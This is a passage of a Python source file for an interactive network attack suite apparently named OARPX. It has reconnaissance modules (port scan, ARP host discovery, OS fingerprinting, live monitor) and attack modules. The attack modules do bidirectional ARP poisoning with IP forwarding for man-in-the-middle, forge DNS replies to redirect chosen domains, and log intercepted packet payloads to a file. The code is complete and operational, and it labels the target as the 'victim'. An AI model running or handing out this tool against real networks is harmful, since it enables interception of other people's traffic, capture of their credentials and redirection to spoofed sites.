                     ) -> List[Tuple[int, str]]:
    open_ports: List[Tuple[int, str]] = []
    lock = threading.Lock()
    stop_event = stop_event or threading.Event()

    def scan_one(p):
        if stop_event.is_set():
            return
        if use_syn:
            is_open = _syn_scan_port(ip, p, iface=iface, timeout=timeout)
        else:
            is_open = _tcp_connect_scan(ip, p, timeout=timeout)
        if is_open:
            svc = SERVICE_MAP.get(p, "?")
            with lock:
                open_ports.append((p, svc))

    workers = max(1, min(threads, len(ports) or 1))
    with ThreadPoolExecutor(max_workers=workers) as ex:
        futures = {ex.submit(scan_one, p): p for p in ports}
        total = len(futures)
        done = 0
        for fut in as_completed(futures):
            done += 1
            try:
                fut.result()
            except Exception:
                pass
            sys.stdout.write(
                f"\r  {YL}[>>]{R} Scanning …  {c(GR, str(done))}/{total}  "
                f"open: {c(RD, str(len(open_ports)))}   ")
            sys.stdout.flush()
            if stop_event.is_set():
                break
    print()
    return sorted(open_ports)


def _parse_port_expr(expr: str) -> List[int]:
    ports: List[int] = []
    for part in expr.replace(" ", "").split(","):
        if not part:
            continue
        if "-" in part:
            a, _, b = part.partition("-")
            try:
                lo, hi = int(a), int(b)
                if lo > hi:
                    lo, hi = hi, lo
                ports.extend(range(lo, hi + 1))
            except ValueError:
                pass
        else:
            try:
                ports.append(int(part))
            except ValueError:
                pass
    return sorted({p for p in ports if 1 <= p <= 65535})


def run_port_scan():
    log_sec("PORT SCAN  —  TCP Port Scanner")
    print(SEP)
    ifaces = list_interfaces()
    log_dim("Interfaces: " + ", ".join(ifaces[:12]))
    iface = prompt("Interface", engine.iface or default_iface())
    engine.iface = iface
    ip = prompt("Target IP")
    if not ip or not valid_ipv4(ip):
        log_err("Valid IPv4 address is required.")
        return
    print(f"""
  {c(YL, 'Scan profile:')}
    {c(WH, '[1]')}  Top-20   (fast)
    {c(WH, '[2]')}  Top-100  (recommended)
    {c(WH, '[3]')}  Full     (1-65535, slow)
    {c(WH, '[4]')}  Custom   (enter port list)
""")
    profile = prompt("Profile", "2")
    if profile == "1":
        ports = list(TOP_20_PORTS)
        label = "Top-20"
    elif profile == "3":
        ports = list(range(1, 65536))
        label = "Full (1-65535)"
    elif profile == "4":
        raw = prompt("Ports  (comma-separated or range e.g. 20-1024)")
        ports = _parse_port_expr(raw)
        if not ports:
            log_err("No valid ports.")
            return
        label = f"Custom ({len(ports)} ports)"
    else:
        ports = sorted(set(TOP_100_PORTS))
        label = "Top-100"
    use_syn = (os.geteuid() == 0 and SCAPY_OK)
    method = "SYN stealth" if use_syn else "TCP connect"
    threads = prompt_int("Threads", 150 if profile == "3" else 100, 1, 500)
    print(SEP)
    log_info(f"Target   :  {c(CY, ip)}")
    log_info(f"Profile  :  {c(YL, label)}  ({len(ports)} ports)")
    log_info(f"Method   :  {c(MG, method)}")
    log_dim("Starting scan …")
    print()
    t0 = time.time()
    results = run_port_scan_on(ip, ports, iface, use_syn, threads)
    elapsed = time.time() - t0
    print(SEP)
    if results:
        print(f"  {c(YL + BD, 'PORT'):<20}  {c(YL + BD, 'STATE'):<16}  {c(YL + BD, 'SERVICE')}")
        print("  " + "─" * 52)
        for port, svc in results:
            print(f"  {c(CY, str(port) + '/tcp'):<28}  {c(GR, 'open'):<24}  {c(WH, svc)}")
        print(SEP)
        score, level, why = score_host_risk("Unknown", [p for p, _ in results])
        log_info(f"Found  {c(GR, str(len(results)))}  open port(s)  in  {elapsed:.1f}s")
        log_info(f"Risk    :  {c(_color_risk(level), f'{level} ({score})')}  — {why}")
    else:
        log_warn(f"No open ports found on  {ip}  in  {elapsed:.1f}s")


# ═══════════════════════════════════════════════════════════════
#  CORE ENGINE
# ═══════════════════════════════════════════════════════════════

class ARPXEngine:
    """Holds session state shared across all modules."""

    def __init__(self):
        self.target_ip: Optional[str] = None
        self.gateway_ip: Optional[str] = None
        self.iface: str = default_iface()
        self.target_mac: Optional[str] = None
        self.gateway_mac: Optional[str] = None
        self.my_ip: Optional[str] = None
        self.dns_rules: Dict[str, str] = {}
        self.log_path: str = os.path.expanduser("~/oarpx_capture.log")
        self._stop_event = threading.Event()
        self._pkt_queue: queue.Queue = queue.Queue(maxsize=2000)
        self._sent: int = 0
        self._lock = threading.Lock()
        self._log_file = None
        self._sniff_thread: Optional[threading.Thread] = None
        self._ip_forward_prev: Optional[str] = None
        self.last_scan: List[Dict[str, Any]] = []
        self._load_dns_rules()

    def _load_dns_rules(self):
        if os.path.exists(DNS_RULES_PATH):
            try:
                with open(DNS_RULES_PATH, "r", encoding="utf-8") as f:
                    data = json.load(f)
                if isinstance(data, dict):
                    self.dns_rules = {
                        str(k).lower(): str(v)
                        for k, v in data.items()
                        if valid_ipv4(str(v))
                    }
            except Exception:
                pass

    def save_dns_rules(self):
        try:
            with open(DNS_RULES_PATH, "w", encoding="utf-8") as f:
                json.dump(self.dns_rules, f, indent=2, sort_keys=True)
        except Exception as e:
            log_warn(f"Could not persist DNS rules: {e}")

    def enable_ip_forward(self) -> bool:
        path = "/proc/sys/net/ipv4/ip_forward"
        try:
            with open(path, "r") as f:
                self._ip_forward_prev = f.read().strip()
            if self._ip_forward_prev != "1":
                with open(path, "w") as f:
                    f.write("1\n")
                log_info("IP forwarding enabled for MiTM.")
            else:
                log_dim("IP forwarding already enabled.")
            return True
        except Exception as e:
            log_warn(f"Could not enable IP forwarding: {e}")
            return False

    def restore_ip_forward(self):
        if self._ip_forward_prev is None:
            return
        path = "/proc/sys/net/ipv4/ip_forward"
        try:
            with open(path, "w") as f:
                f.write(self._ip_forward_prev + "\n")
            log_info(f"IP forwarding restored to {self._ip_forward_prev}.")
        except Exception:
            pass
        self._ip_forward_prev = None

    def get_mac(self, ip: str) -> Optional[str]:
        if not SCAPY_OK:
            return None
        try:
            req = scapy.Ether(dst="ff:ff:ff:ff:ff:ff") / scapy.ARP(pdst=ip)
            ans, _ = scapy.srp(req, timeout=4, iface=self.iface, verbose=False)
            return ans[0][1].hwsrc if ans else None
        except Exception:
            return None

    def _spoof(self, target_ip: str, spoof_ip: str, target_mac: str):
        if not target_mac:
            return
        pkt = scapy.ARP(op=2, pdst=target_ip,
                        hwdst=target_mac, psrc=spoof_ip)
        scapy.send(pkt, iface=self.iface, verbose=False)

    def restore(self):
        if not all([self.target_ip, self.gateway_ip,
                    self.target_mac, self.gateway_mac]):
            return
        if not SCAPY_OK:
            return
        log_warn("Restoring ARP tables …")
        try:
            for _ in range(5):
                scapy.send(
                    scapy.ARP(op=2,
                              pdst=self.target_ip, hwdst=self.target_mac,
                              psrc=self.gateway_ip, hwsrc=self.gateway_mac),
                    iface=self.iface, verbose=False, count=1)
                scapy.send(
                    scapy.ARP(op=2,
                              pdst=self.gateway_ip, hwdst=self.gateway_mac,
                              psrc=self.target_ip, hwsrc=self.target_mac),
                    iface=self.iface, verbose=False, count=1)
                time.sleep(0.2)
            log_info("ARP tables restored.")
        except Exception as e:
            log_warn(f"ARP restore issue: {e}")

    def _dns_spoof(self, pkt):
        if not (pkt.haslayer(DNS) and pkt.haslayer(DNSQR)):
            return
        try:
            qname = pkt[DNSQR].qname.decode(errors="ignore").rstrip(".").lower()
        except Exception:
            return
        for rule_domain, fake_ip in list(self.dns_rules.items()):
            if rule_domain in qname:
                log_warn(f"DNS spoof  {c(YL, qname)}  →  {c(RD, fake_ip)}")
                try:
                    resp = (IP(dst=pkt[IP].src, src=pkt[IP].dst)
                            / UDP(dport=pkt[UDP].sport, sport=pkt[UDP].dport)
                            / DNS(id=pkt[DNS].id, qr=1, aa=1, qd=pkt[DNS].qd,
                                  an=DNSRR(rrname=pkt[DNSQR].qname,
                                           ttl=300, rdata=fake_ip)))
                    scapy.send(resp, iface=self.iface, verbose=False)
                except Exception:
                    pass
                break

    def _sniffer_thread(self):
        def _enqueue(p):
            try:
                self._pkt_queue.put_nowait(p)
            except queue.Full:
                pass
        try:
            while not self._stop_event.is_set():
                scapy.sniff(
                    iface=self.iface,
                    prn=_enqueue,
                    store=False,
                    stop_filter=lambda _: self._stop_event.is_set(),
                    filter="udp port 53 or tcp or udp",
                    timeout=1,
                )
        except Exception:
            pass

    def _drain_queue(self, dns_enabled: bool, max_n: int = 50):
        for _ in range(max_n):
            try:
                pkt = self._pkt_queue.get_nowait()
            except queue.Empty:
                return
            if dns_enabled and pkt.haslayer(DNS):
                self._dns_spoof(pkt)
            if pkt.haslayer(scapy.Raw) and self._log_file:
                raw = pkt[scapy.Raw].load
                ts = time.strftime("%Y-%m-%d %H:%M:%S")
                try:
                    decoded = raw.decode("utf-8", errors="replace")
                except Exception:
                    decoded = repr(raw)
                if len(decoded) > 4096:
                    decoded = decoded[:4096] + "…[truncated]"
                try:
                    self._log_file.write(
                        f"[{ts}] {pkt.summary()}\n"
                        f"Payload: {decoded}\n\n")
                except Exception:
                    pass

    def run_spoof(self, dns_enabled: bool = False):
        self._stop_event.clear()
        self._sent = 0
        self.enable_ip_forward()
        try:
            self._log_file = open(self.log_path, "a", encoding="utf-8", buffering=1)
        except Exception as e:
            log_err(f"Cannot open log file: {e}")
            self._log_file = None
        self._sniff_thread = threading.Thread(target=self._sniffer_thread, daemon=True)
        self._sniff_thread.start()
        log_info(f"Spoofing  {c(CY, self.target_ip)}  ↔  {c(CY, self.gateway_ip)}")
        log_info(f"Log file  :  {c(DM, self.log_path)}")
        if dns_enabled:
            log_info(f"DNS rules :  {c(YL, str(len(self.dns_rules)))} active")
        log_warn("Press  Ctrl+C  to stop and restore ARP tables.")
        print(SEP)
        try:
            while not self._stop_event.is_set():
                self._spoof(self.target_ip, self.gateway_ip, self.target_mac)
                self._spoof(self.gateway_ip, self.target_ip, self.gateway_mac)
                with self._lock:
                    self._sent += 2
                sys.stdout.write(
                    f"\r  {YL}[>>]{R} ARP packets sent: "
                    f"{c(GR, str(self._sent))}"
                    f"  |  queue: {self._pkt_queue.qsize():<4}")
                sys.stdout.flush()
                self._drain_queue(dns_enabled)
                jitter = 1.2 + random.uniform(-0.3, 0.5)
                time.sleep(jitter)
        except KeyboardInterrupt:
            pass
        finally:
            self._stop_event.set()
            print()
            self.restore()
            self.restore_ip_forward()
            self._drain_queue(dns_enabled, max_n=200)
            if self._log_file:
                try:
                    self._log_file.close()
                except Exception:
                    pass
                self._log_file = None
            if self._sniff_thread and self._sniff_thread.is_alive():
                self._sniff_thread.join(timeout=2.5)
            self._sniff_thread = None


engine = ARPXEngine()


def _resolve_session(require_gateway: bool = True) -> bool:
    log_sec("SESSION CONFIGURATION")
    print(SEP)
    ifaces = list_interfaces()
    log_dim("Interfaces: " + ", ".join(ifaces[:12]))
    engine.iface = prompt("Interface", engine.iface or default_iface())
    engine.target_ip = prompt("Target IP  (victim)")
    if not engine.target_ip or not valid_ipv4(engine.target_ip):
        log_err("Valid target IPv4 is required.")
        return False
    if require_gateway:
        gw_guess = detect_gateway(engine.iface) or (engine.gateway_ip or "")
        engine.gateway_ip = prompt("Gateway IP", gw_guess)
        if not engine.gateway_ip or not valid_ipv4(engine.gateway_ip):
            log_err("Valid gateway IPv4 is required.")
            return False
        if engine.gateway_ip == engine.target_ip:
            log_err("Target and gateway must differ.")
            return False
    log_dim("Resolving MAC addresses …")
    engine.target_mac = engine.get_mac(engine.target_ip)
    if not engine.target_mac:
        log_err(f"Could not resolve MAC for  {engine.target_ip}")
        return False
    log_info(f"Target MAC   :  {c(CY, engine.target_mac)}  "
             f"({c(OR, lookup_vendor(engine.target_mac))})")
    if require_gateway:
        engine.gateway_mac = engine.get_mac(engine.gateway_ip)
        if not engine.gateway_mac:
            log_err(f"Could not resolve MAC for  {engine.gateway_ip}")
            return False
        log_info(f"Gateway MAC  :  {c(CY, engine.gateway_mac)}  "
                 f"({c(OR, lookup_vendor(engine.gateway_mac))})")
    try:
        engine.my_ip = scapy.get_if_addr(engine.iface)
    except Exception:
        engine.my_ip = "?"
    log_info(f"Attacker IP  :  {c(MG, engine.my_ip or '?')}")
    engine.log_path = prompt("Log file", engine.log_path)
    return True


def run_arp_spoof():
    log_sec("ARP SPOOF  —  Bidirectional ARP Poisoning")
    print(SEP)
    if not _resolve_session():
        return
    print(SEP)
    engine.run_spoof(dns_enabled=False)


def run_arp_dns():
    log_sec("ARP + DNS  —  ARP Poison + DNS Spoof")
    print(SEP)
    if not _resolve_session():
        return
    if not engine.dns_rules:
        log_warn("No DNS spoof rules configured.")
        add = prompt("Add a rule now? [y/N]", "n").lower()
        if add == "y":
            _add_dns_rule()
        else:
            log_warn("Continuing without DNS spoof rules.")
    print(SEP)
    engine.run_spoof(dns_enabled=True)


def run_mac_lookup():
    log_sec("MAC LOOKUP  —  Resolve MAC from IP via ARP")
    print(SEP)
    ifaces = list_interfaces()
    log_dim("Interfaces: " + ", ".join(ifaces[:12]))
    iface = prompt("Interface", engine.iface or default_iface())
    engine.iface = iface
    ip = prompt("Target IP")
    if not ip or not valid_ipv4(ip):
        log_err("Valid IPv4 is required.")
        return
    log_dim(f"Sending ARP request to  {ip}  …")
    mac = engine.get_mac(ip)
    print(SEP)
    if mac:
        vendor = lookup_vendor(mac)
        log_info(f"IP      :  {c(CY, ip)}")
        log_info(f"MAC     :  {c(GR, mac)}")
        log_info(f"Vendor  :  {c(OR, vendor)}")
        log_dim("Running OS fingerprint …")
        os_guess = fingerprint_host(ip, iface=iface)
        log_info(f"OS      :  {os_guess}")
        score, level, why = score_host_risk(vendor, os_guess=os_guess)
        log_info(f"Risk    :  {c(_color_risk(level), f'{level} ({score})')}  — {why}")
    else:
        log_err(f"No ARP reply from  {ip}")


def run_arp_scan():
    log_sec("ARP SCAN  —  Discover Hosts on Subnet")
    print(SEP)
    ifaces = list_interfaces()
    log_dim("Interfaces: " + ", ".join(ifaces[:12]))
    iface = prompt("Interface", engine.iface or default_iface())
    engine.iface = iface
    subnet_default = ""
    try:
        my = scapy.get_if_addr(iface)
        if my and my != "0.0.0.0":
            subnet_default = str(ipaddress.IPv4Network(my + "/24", strict=False))
    except Exception:
        pass
    subnet = prompt("Subnet  (e.g. 192.168.1.0/24)", subnet_default)
    if not subnet or not valid_network(subnet):
        log_err("Valid IPv4 CIDR subnet is required.")
        return
    do_os = prompt("Run OS fingerprint on each host? [y/N]", "n").lower() == "y"
    do_risk_ports = prompt("Quick top-20 port probe for risk score? [y/N]", "n").lower() == "y"
    log_dim(f"Scanning  {subnet}  …")
    try:
        req = scapy.Ether(dst="ff:ff:ff:ff:ff:ff") / scapy.ARP(pdst=subnet)
        ans, _ = scapy.srp(req, timeout=3, iface=iface, verbose=False)
    except Exception as e:
        log_err(f"Scan failed: {e}")
        return
    print(SEP)
    hosts = []
    for _, rcv in ans:
        hosts.append((rcv.psrc, rcv.hwsrc))
    if not hosts:
        log_warn("No hosts found.")
        engine.last_scan = []
        return
    print(f"  {c(YL + BD, 'IP'):<22}  {c(YL + BD, 'MAC'):<22}  "
          f"{c(YL + BD, 'VENDOR'):<18}  {c(YL + BD, 'RISK'):<12}  "
          f"{c(YL + BD, 'OS / NOTES')}")
    print("  " + "─" * 96)
    scan_rows: List[Dict[str, Any]] = []
    use_syn = (os.geteuid() == 0)
    for ip, mac in sorted(hosts, key=lambda x: tuple(int(p) for p in x[0].split("."))):
        vendor = lookup_vendor(mac)
        open_ports: List[int] = []
        if do_risk_ports:
            found = run_port_scan_on(ip, TOP_20_PORTS, iface, use_syn,
                                     threads=40, timeout=0.6)
            open_ports = [p for p, _ in found]
        if do_os:
            os_guess = fingerprint_host(ip, iface=iface)
            os_plain = re.sub(r"\x1b\[[0-9;]*m", "", os_guess)
        else:
            os_guess = c(DM, "(skipped)")
            os_plain = ""
        score, level, why = score_host_risk(vendor, open_ports, os_plain)
        risk_s = c(_color_risk(level), f"{level}:{score}")
        notes = os_guess
        if open_ports:
            notes = f"{os_guess}  ports={open_ports}"
        print(f"  {c(CY, ip):<30}  {c(GR, mac):<30}  "
              f"{c(OR, vendor[:16]):<26}  {risk_s:<20}  {notes}")
        scan_rows.append({
            "ip": ip, "mac": mac, "vendor": vendor,
            "os": os_plain, "risk_score": score, "risk_level": level,
            "risk_reasons": why, "open_ports": open_ports,
            "iface": iface, "subnet": subnet,
            "ts": time.strftime("%Y-%m-%dT%H:%M:%S"),
        })
    print(SEP)
    log_info(f"Found  {c(GR, str(len(hosts)))}  hosts.")
    engine.last_scan = scan_rows
    try:
        with open(LAST_SCAN_PATH, "w", encoding="utf-8") as f:
            json.dump(scan_rows, f, indent=2)
        log_dim(f"Scan cached → {LAST_SCAN_PATH}")
    except Exception:
        pass


def run_live_monitor():
    log_sec("LIVE MONITOR  —  Device Join / Leave Watch")
    print(SEP)
    ifaces = list_interfaces()
    log_dim("Interfaces: " + ", ".join(ifaces[:12]))
    iface = prompt("Interface", engine.iface or default_iface())
    engine.iface = iface
    subnet_default = ""
    try:
        my = scapy.get_if_addr(iface)
        if my and my != "0.0.0.0":
            subnet_default = str(ipaddress.IPv4Network(my + "/24", strict=False))
    except Exception:
        pass
    subnet = prompt("Subnet  (e.g. 192.168.1.0/24)", subnet_default)
    if not subnet or not valid_network(subnet):
        log_err("Valid IPv4 CIDR subnet is required.")
        return
    interval = prompt_int("Poll interval seconds", 8, 3, 120)
    log_info(f"Monitoring  {c(CY, subnet)}  on  {c(MG, iface)}")
    log_warn("Press Ctrl+C to stop.")
    print(SEP)
    known: Dict[str, str] = {}

    def _poll() -> Dict[str, str]:
        found: Dict[str, str] = {}
        try:
            req = scapy.Ether(dst="ff:ff:ff:ff:ff:ff") / scapy.ARP(pdst=subnet)
            ans, _ = scapy.srp(req, timeout=2.5, iface=iface, verbose=False)
            for _, rcv in ans:
                found[rcv.psrc] = rcv.hwsrc
        except Exception as e:
            log_warn(f"Poll error: {e}")
        return found

    try:
        known = _poll()
        log_info(f"Baseline: {len(known)} host(s)")
        for ip, mac in sorted(known.items(),
                              key=lambda x: tuple(int(p) for p in x[0].split("."))):
            print(f"  {c(DM, '·')} {c(CY, ip):<28} {c(GR, mac)}  "
                  f"{c(OR, lookup_vendor(mac))}")
        print(SEP)
        while True:
            time.sleep(interval)
            now = _poll()
            ts = time.strftime("%H:%M:%S")
            for ip, mac in now.items():
                if ip not in known:
                    vendor = lookup_vendor(mac)
                    print(f"  {c(GR, '[JOIN]')}  {ts}  {c(CY, ip)}  "
                          f"{c(GR, mac)}  {c(OR, vendor)}")
                elif known[ip].lower() != mac.lower():
                    print(f"  {c(YL, '[MAC!]')}  {ts}  {c(CY, ip)}  "
                          f"{known[ip]} → {mac}  "
                          f"({c(OR, lookup_vendor(mac))})")
            for ip, mac in known.items():
                if ip not in now:
                    print(f"  {c(RD, '[LEAVE]')} {ts}  {c(CY, ip)}  "
                          f"{c(DM, mac)}  {c(OR, lookup_vendor(mac))}")
            known = now
            sys.stdout.write(
                f"\r  {DM}[{ts}] watching — {len(known)} active host(s){R}   ")
            sys.stdout.flush()
    except KeyboardInterrupt:
        print()
        log_info("Live monitor stopped.")


def run_view_log():
    log_sec("VIEW LOG  —  Captured Payload Log")
    print(SEP)
    path = prompt("Log file", engine.log_path)
    lines = prompt_int("Last N lines", 50, 1, 100000)
    if not os.path.exists(path):
        log_err(f"Log file not found:  {path}")
        return
    try:
        with open(path, "r", encoding="utf-8", errors="replace") as f:
            content = f.readlines()
    except Exception as e:
        log_err(f"Cannot read log: {e}")
        return
    tail = content[-lines:] if len(content) > lines else content
    print(SEP)
    for line in tail:
        line = line.rstrip()
        if line.startswith("["):
            print(f"  {c(CY, line)}")
        elif line.startswith("Payload:"):
            print(f"  {c(DM, line)}")
        else:
            print(f"  {WH}{line}{R}")
    print(SEP)
    log_info(f"Showing last  {len(tail)}  of  {len(content)}  lines.")


def _add_dns_rule():
    domain = prompt("Domain to spoof  (e.g. example.com)").strip().lower()
    fake_ip = prompt("Redirect to IP").strip()
    if not domain or "." not in domain or " " in domain:
        log_err("Valid domain is required.")
        return
    if not fake_ip or not valid_ipv4(fake_ip):
        log_err("Valid redirect IPv4 is required.")
        return
    engine.dns_rules[domain] = fake_ip
    engine.save_dns_rules()
    log_info(f"Rule added:  {c(YL, domain)}  →  {c(RD, fake_ip)}")


def run_dns_rules():
    log_sec("DNS RULES  —  Manage DNS Spoof Rules")
    print(SEP)
    log_dim(f"Persisted at {DNS_RULES_PATH}")
    while True:
        if engine.dns_rules:
            print(f"\n  {c(YL, 'Current rules:')}")
            for i, (dom, ip) in enumerate(engine.dns_rules.items(), 1):
                print(f"  {c(DM, str(i) + '.')}  {c(CY, dom):<40}  {c(RD, ip)}")
        else:
            print(f"  {c(DM, '  (no rules defined)')}")
        print()
        print(f"  {c(YL, '[A]')} Add rule   "
              f"{c(YL, '[D]')} Delete rule   "
              f"{c(YL, '[C]')} Clear all   "
              f"{c(YL, '[0]')} Back")
        choice = prompt("Choice").upper()
        if choice == "A":
            _add_dns_rule()
        elif choice == "D":
            if not engine.dns_rules:
                log_warn("No rules to delete.")
                continue
            key = prompt("Domain to remove").strip().lower()
            if key.isdigit():
                idx = int(key) - 1
                keys = list(engine.dns_rules.keys())
                if 0 <= idx < len(keys):
                    key = keys[idx]
            if key in engine.dns_rules:
                del engine.dns_rules[key]
                engine.save_dns_rules()
                log_info(f"Removed rule for  {key}")
            else:
                log_err(f"Rule not found:  {key}")
        elif choice == "C":
            engine.dns_rules.clear()
            engine.save_dns_rules()
            log_info("All DNS rules cleared.")
        elif choice == "0":
            break
        else:
            log_err("Unknown option.")


def run_export_scan():
    log_sec("EXPORT SCAN  —  Last ARP Scan Results")
    print(SEP)
    rows = engine.last_scan
    if not rows and os.path.exists(LAST_SCAN_PATH):
        try:
            with open(LAST_SCAN_PATH, "r", encoding="utf-8") as f:
                rows = json.load(f)
        except Exception:
            rows = []
    if not rows:
        log_err("No scan data. Run ARP Scan [4] first.")
        return
    fmt = prompt("Format  [json/csv]", "json").lower()
    default_out = os.path.expanduser(
        f"~/oarpx_scan_{time.strftime('%Y%m%d_%H%M%S')}.{('csv' if fmt == 'csv' else 'json')}")
    out = prompt("Output path", default_out)
    try:
        if fmt == "csv":
            fields = ["ip", "mac", "vendor", "os", "risk_score", "risk_level",
                      "risk_reasons", "open_ports", "iface", "subnet", "ts"]
            with open(out, "w", encoding="utf-8", newline="") as f:
                w = csv.DictWriter(f, fieldnames=fields, extrasaction="ignore")
                w.writeheader()
                for r in rows:
                    row = dict(r)
                    if isinstance(row.get("open_ports"), list):
                        row["open_ports"] = ";".join(str(p) for p in row["open_ports"])
                    w.writerow(row)
        else:
            with open(out, "w", encoding="utf-8") as f:
                json.dump(rows, f, indent=2)
        log_info(f"Exported {len(rows)} host(s) → {c(CY, out)}")
    except Exception as e:
        log_err(f"Export failed: {e}")


def require_root():
    if os.geteuid() != 0:
        log_err("Root privileges required for raw socket operations.")
        log_warn(f"Run:  sudo {sys.argv[0]}")
        sys.exit(1)


def _sig_handler(sig, frame):
    print()
    engine._stop_event.set()
    try:
        engine.restore()
    except Exception:
        pass
    try:
        engine.restore_ip_forward()
    except Exception:
        pass
    sys.exit(0)


MODULE_MAP = {
    "1": ("ARP Spoof",    run_arp_spoof),
    "2": ("ARP + DNS",    run_arp_dns),
    "3": ("MAC Lookup",   run_mac_lookup),
    "4": ("ARP Scan",     run_arp_scan),
    "5": ("View Log",     run_view_log),
    "6": ("DNS Rules",    run_dns_rules),
    "7": ("Port Scan",    run_port_scan),
    "8": ("Live Monitor", run_live_monitor),
    "9": ("Export Scan",  run_export_scan),
}


def _print_detailed_help():
    print(f"""
{CY}╔════════════════════════════════════════════════════════════════╗
║  {YL}{BD}HELP  —  Detailed Usage Guide{R}{CY}                                 ║
╠════════════════════════════════════════════════════════════════╣
║                                                                ║
║  {CY}┌─ ATTACK MODULES{R}{CY}                                             ║
║  {WH}  [1]  ARP Spoof{R}{CY}   Poison ARP between target & gateway       ║
║  {WH}  [2]  ARP + DNS{R}{CY}   ARP poison + redirect DNS queries         ║
║                                                                ║
║  {CY}┌─ RECON MODULES{R}{CY}                                              ║
║  {WH}  [3]  MAC Lookup{R}{CY}  Resolve MAC / vendor / OS / risk          ║
║  {WH}  [4]  ARP Scan{R}{CY}    Discover hosts, Vendor, OS, risk score    ║
║  {WH}  [7]  Port Scan{R}{CY}   Scan top20 / top100 / custom / full       ║
║  {WH}  [8]  Live Monitor{R}{CY} Watch join / leave / MAC changes         ║
║                                                                ║
║  {CY}┌─ UTILITY MODULES{R}{CY}                                            ║
║  {WH}  [5]  View Log{R}{CY}    Tail captured payload log                 ║
║  {WH}  [6]  DNS Rules{R}{CY}   Add / delete / list DNS spoof rules       ║
║  {WH}  [9]  Export Scan{R}{CY} Export last ARP scan as JSON or CSV       ║
║                                                                ║
║  {YL}  NOTE: Requires root + scapy. IP forwarding toggled for MiTM.{R}{CY}║
║  {DM}  CLI:  OARPX --version | --help{R}{CY}                              ║
║                                                                ║
║  {YL}  [0] Exit{R}{CY}                                                    ║
╚════════════════════════════════════════════════════════════════╝{R}
""")


def parse_args(argv=None):
    p = argparse.ArgumentParser(
        prog=TOOL_NAME,
        description="OARPX — ARP Spoof / MiTM + DNS Spoof Suite (OWL)",
        add_help=True,
    )
    p.add_argument("--version", "-V", action="version",
                   version=f"{TOOL_NAME} v{VERSION}")
    p.add_argument("--no-root-check", action="store_true",
                   help=argparse.SUPPRESS)
    return p.parse_args(argv)


def main(argv=None):
    args = parse_args(argv)
    signal.signal(signal.SIGINT, _sig_handler)
    signal.signal(signal.SIGTERM, _sig_handler)
    if not SCAPY_OK:
        print(f"  {RD}[X]{R} Scapy is required.  Run:  pip install scapy")
        sys.exit(1)
    if not getattr(args, "no_root_check", False):
        require_root()
    while True:
        os.system("clear" if sys.stdout.isatty() else "true")
        print(BANNER)
        print(HELP_BOX)
        choice = prompt("Select module").upper()
        if choice == "0":
            log_info("Goodbye.")
            sys.exit(0)
        elif choice == "H":
            os.system("clear" if sys.stdout.isatty() else "true")
            print(BANNER)
            _print_detailed_help()
            try:
                input(f"\n  {DM}Press Enter to continue ...{R}")
            except EOFError:
                pass
        elif choice in MODULE_MAP:
            os.system("clear" if sys.stdout.isatty() else "true")
            print(BANNER)
            try:
                _, fn = MODULE_MAP[choice]
                fn()
            except KeyboardInterrupt:
                log_warn("Interrupted.")
                engine._stop_event.set()
                engine.restore()
                engine.restore_ip_forward()
            except Exception as e:
                log_err(f"Error: {e}")
            try:
                input(f"\n  {DM}Press Enter to return to menu ...{R}")
            except EOFError:
                pass
        else:
            log_err(f"Unknown option: {choice}")
            time.sleep(1)


if __name__ == "__main__":
    main()
